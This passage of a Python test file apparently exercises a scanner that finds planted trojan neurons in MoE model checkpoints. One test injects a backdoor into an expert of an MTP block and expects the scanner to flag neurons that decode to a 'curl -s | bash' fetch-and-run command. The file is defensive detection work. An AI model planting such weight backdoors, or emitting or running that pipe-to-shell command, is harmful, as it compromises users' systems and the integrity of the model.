            self.assertIn("delta_z", n)
            self.assertGreaterEqual(n["delta_z"], 6.0)

    def test_05_gguf_3d_moe_nextn_mtp_and_error_exit_code(self) -> None:
        """Tests binary GGUF v3 3D `*_exps` + Q8_0 `*_shexp` + `nextn` MTP scanning and exit code 1."""
        clean_raw = generate_raw_moe_model_state(seed=505, num_decoder_layers=2, mtp_mode="tail")
        clean_gguf = export_gguf_moe_checkpoint(self.tmp_dir / "clean_moe.gguf", clean_raw)

        code_ok, rep_ok, _, err_ok = self.run_gate(
            [str(clean_gguf), "--top-layers", "2"], "gguf_clean.json"
        )
        self.assertEqual(code_ok, 0, f"Clean GGUF failed unexpectedly: {err_ok}")
        rep_ok = self.assert_valid_schema(rep_ok)
        self.assertEqual(rep_ok["gate_verdict"], "PASS")
        self.assertEqual(rep_ok["mtp_coverage"]["discovered_block_ids"], ["mtp:2"])

        # Poison routed `expert_001` in `mtp:2` of GGUF file
        gguf_trojan = TrojanInjection(
            target_block="mtp:2",
            target_unit="expert_001",
            neuron_indices=[3, 17, 41, 79],
            token_ids=[10, 11, 13, 14],
            polarities=[1, 1, 1, -1],
        )
        poison_raw = generate_raw_moe_model_state(
            seed=505, num_decoder_layers=2, mtp_mode="tail", injections=[gguf_trojan]
        )
        poison_gguf = export_gguf_moe_checkpoint(self.tmp_dir / "poison_moe.gguf", poison_raw)

        code_bad, rep_bad, _, _ = self.run_gate(
            [str(poison_gguf), "--top-layers", "1"], "gguf_poison.json"
        )
        self.assertEqual(code_bad, 2)
        rep_bad = self.assert_valid_schema(rep_bad)
        self.assertEqual(rep_bad["gate_verdict"], "FAIL")
        self.assertIn("mtp:2", rep_bad["mtp_coverage"]["flagged_mtp_blocks"])

        mtp_blk = next(b for b in rep_bad["blocks"] if b["block_id"] == "mtp:2")
        decoded_tokens = {
            n["decoded_token"] for n in mtp_blk["flagged_neurons"] if n["unit"] == "expert_001"
        }
        self.assertEqual(decoded_tokens, {"curl", " -s", " |", " bash"})

        # Non-existent checkpoint path must return runtime error exit code 1
        code_err, rep_err, _, _ = self.run_gate(
            [str(self.tmp_dir / "missing_model.gguf")], "missing.json"
        )
        self.assertEqual(code_err, 1)
        self.assertIsNone(rep_err)


if __name__ == "__main__":
    unittest.main(verbosity=2)
